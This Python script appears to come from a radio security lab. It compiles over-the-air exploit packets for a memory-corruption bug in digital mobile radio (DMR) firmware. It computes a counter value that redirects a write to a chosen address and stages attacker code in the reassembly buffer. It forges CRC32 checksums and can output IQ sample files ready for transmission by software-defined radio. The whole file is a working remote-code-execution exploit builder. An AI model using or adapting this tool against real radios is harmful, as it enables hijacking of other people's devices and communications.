#!/usr/bin/env python3
"""Byte-exact .032 bug-2 packet compiler. Building never transmits."""
import argparse
import hashlib
import json
import pathlib
import struct
import sys

ROOT = pathlib.Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "lib"))
import dmr_packets as A
import dmr_fec as C

BASE = 0x3BFD4
BUFFER = BASE + 0x5A
COUNTER = BASE + 0x384
HEAD = bytes.fromhex("0000000012277e277e")

def number(s):
    return int(s, 0)

def sha(data):
    return hashlib.sha256(data).hexdigest()

def force_crc32(content, offset, desired):
    """Solve a four-byte unconstrained prefix field over GF(2)."""
    b=bytearray(content);b[offset:offset+4]=bytes(4)
    origin=A.payload_crc32(b);basis={}
    for bit in range(32):
        q=bytearray(b);q[offset+bit//8]^=1<<(bit%8)
        v=A.payload_crc32(q)^origin;mask=1<<bit
        while v:
            pivot=v.bit_length()-1
            if pivot not in basis:
                basis[pivot]=(v,mask);break
            x,m=basis[pivot];v^=x;mask^=m
    v=desired^origin;mask=0
    while v:
        x,m=basis[v.bit_length()-1];v^=x;mask^=m
    b[offset:offset+4]=mask.to_bytes(4,'little')
    assert A.payload_crc32(b)==desired
    return bytes(b)

def make_plan(target, payload, *, mode="complete", tail=b"", retries=0,
              dst=123, src=1234567, seq=0, cc=1, stage=b"", stage_offset=18):
    if not payload or not 0 <= target <= 0xffffffff:
        raise ValueError("nonempty payload and a u32 target required")
    if not (0 <= seq < 8 and 0 <= cc < 16 and 0 < dst < 0x1000000 and 0 < src < 0x1000000):
        raise ValueError("invalid DMR ID, sequence, or color code")
    if retries < 0 or mode in ("complete", "complete_exact") and retries:
        raise ValueError("complete mode requires retries=0; compare retries in truncated mode")
    v = (target - BUFFER - 10) & 0xffffffff
    prefix = bytearray(820)
    prefix[:len(HEAD)] = HEAD
    if stage:
        if stage_offset < len(HEAD) or stage_offset+len(stage)>810 or (BUFFER+stage_offset)&1:
            raise ValueError("staged code must be halfword-aligned and fit between the header and counter")
        prefix[stage_offset:stage_offset+len(stage)]=stage
    struct.pack_into("<I", prefix, 810, v)
    if mode == "complete_exact":
        region=payload+tail
        if len(region)%10 or len(region)<4:
            raise ValueError('complete_exact needs a whole-block payload and tail')
        patch=760
        if stage and stage_offset+len(stage)>patch:
            raise ValueError('CRC fixup overlaps staged code')
        content=force_crc32(bytes(prefix)+region[:-4],patch,int.from_bytes(region[-4:],'little'))
        p=A.build_payload_P(content);sent=len(p)//10
        assert p[820:]==region
    elif mode == "complete":
        if tail:
            raise ValueError("complete mode appends its own padding and CRC; use truncated for an exact tail")
        content = bytes(prefix) + payload
        p = A.build_payload_P(content)
        sent = len(p) // 10
    else:
        needed = (-len(payload)) % 10
        if len(tail) != needed:
            raise ValueError(f"truncated mode needs exactly {needed} explicit tail bytes (read/preserve adjacent data)")
        region = payload + tail
        sent = 82 + len(region) // 10
        if sent > 126:
            raise ValueError("truncated mode supports at most 440 redirected bytes")
        content = bytes(prefix) + region
        content += bytes(1266 - len(content))
        p = A.build_payload_P(content)
    if len(p) // 10 > 127:
        raise ValueError("packet exceeds the 7-bit block count")
    blocks = A.split_blocks(p)
    redirected = b"".join(blocks[82:sent])
    if target + len(redirected) > 0x100000000:
        raise ValueError("redirected write wraps the address space")
    frames = []
    for copy in range(retries + 1):
        hdr = A.build_confirmed_header(len(blocks), dst, src, group=False,
                                       first_try=copy == 0, send_seq=seq)
        frames.append(hdr)
        frames.extend(A.make_confirmed_block(b, i) for i, b in enumerate(blocks[:sent]))
    plan = dict(schema="dm32-packet-lab/1", target=target, counter_value=v,
                mode=mode, dst=dst, src=src, send_seq=seq, cc=cc,
                retries=retries, declared_blocks=len(blocks), sent_blocks_per_copy=sent,
                copies=retries+1, payload_hex=payload.hex(), content_sha256=sha(content),
                actual_redirected_hex=redirected.hex(), redirected_length=len(redirected),
                collateral_tail_hex=redirected[len(payload):].hex(),
                counter_block_hex=blocks[81].hex(),
                prefix_write_start=BUFFER, prefix_write_end=COUNTER,
                counter_and_adjacent_write_start=COUNTER,
                counter_and_adjacent_write_end=COUNTER+10,
                staged_address=BUFFER+stage_offset if stage else None,
                staged_hex=stage.hex(),
                frame_bytes_sha256=sha(b"".join(frames)),
                evidence="offline packet geometry; not a receiver execution result")
    if mode=='complete_exact':
        plan['crc_fixup_offset']=760
        plan['crc_fixup_hex']=content[760:764].hex()
        plan['payload_crc32']=int.from_bytes(p[-4:],'little')
    return plan, content, frames

def encode_iq(plan, frames, path, fmt, amp):
    import numpy as np
    import dmr_modulation as F
    if not 0 < amp <= 1:
        raise ValueError("amplitude must be in (0,1]")
    devs = [1944.0 if i % 2 == 0 else -1944.0 for i in range(288)]
    per = 1 + plan["sent_blocks_per_copy"]
    for i, data in enumerate(frames):
        kind = plan['frame_kinds'][i] if 'frame_kinds' in plan else "DATA_HEAD" if i % per == 0 else "1/2_DATA"
        burst = C.build_data_burst(C.bptc_encode(data), kind, plan["cc"], "MS")
        devs.extend(C.burst_to_devs(burst))
        devs.extend([0.0] * 156)
    iq, fs = F.devs_to_iq_c4fm(np.asarray(devs), foffset_hz=1750.0)
    if fmt == "cs8":
        out = np.empty(iq.size * 2, dtype=np.int8)
        out[0::2] = np.rint(iq.real * amp * 127).astype(np.int8)
        out[1::2] = np.rint(iq.imag * amp * 127).astype(np.int8)
    else:
        out = np.empty(iq.size * 2, dtype="<i2")
        out[0::2] = np.rint(iq.real * amp * 2047).astype("<i2")
        out[1::2] = np.rint(iq.imag * amp * 2047).astype("<i2")
    out.tofile(path)
    return dict(path=str(path.resolve()), format=fmt, amplitude=amp, sample_rate=fs,
                samples=int(iq.size), duration_seconds=iq.size/fs, sha256=sha(out.tobytes()))

def main():
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--target", type=number, required=True)
    g = ap.add_mutually_exclusive_group(required=True)
    g.add_argument("--hex")
    g.add_argument("--payload", type=pathlib.Path)
    ap.add_argument("--mode", choices=["complete", "complete_exact", "truncated"], default="complete")
    ap.add_argument("--tail-hex", default="")
    ap.add_argument("--stage-payload", type=pathlib.Path, help="place code in ordinary reassembly bytes before block 81")
    ap.add_argument("--stage-offset", type=number, default=18)
    ap.add_argument("--retries", type=int, default=0)
    ap.add_argument("--dst", type=number, required=True)
    ap.add_argument("--src", type=number, default=1234567)
    ap.add_argument("--seq", type=int, default=0)
    ap.add_argument("--cc", type=int, default=1)
    ap.add_argument("--out", type=pathlib.Path, required=True)
    ap.add_argument("--iq", choices=["cs8", "sc16q11"])
    ap.add_argument("--amp", type=float, default=0.5)
    a = ap.parse_args()
    payload = a.payload.read_bytes() if a.payload else bytes.fromhex(a.hex)
    plan, content, frames = make_plan(a.target, payload, mode=a.mode,
        tail=bytes.fromhex(a.tail_hex), retries=a.retries, dst=a.dst, src=a.src, seq=a.seq, cc=a.cc,
        stage=a.stage_payload.read_bytes() if a.stage_payload else b"",stage_offset=a.stage_offset)
    a.out.mkdir(parents=True, exist_ok=False)
    (a.out/"dmr-message.bin").write_bytes(content)
    (a.out/"dmr-records.bin").write_bytes(b"".join(frames))
    if a.iq:
        plan["iq"] = encode_iq(plan, frames, a.out/("tx."+a.iq), a.iq, a.amp)
    (a.out/"plan.json").write_text(json.dumps(plan, indent=2)+"\n")
    print(json.dumps(plan, indent=2))

if __name__ == "__main__":
    main()
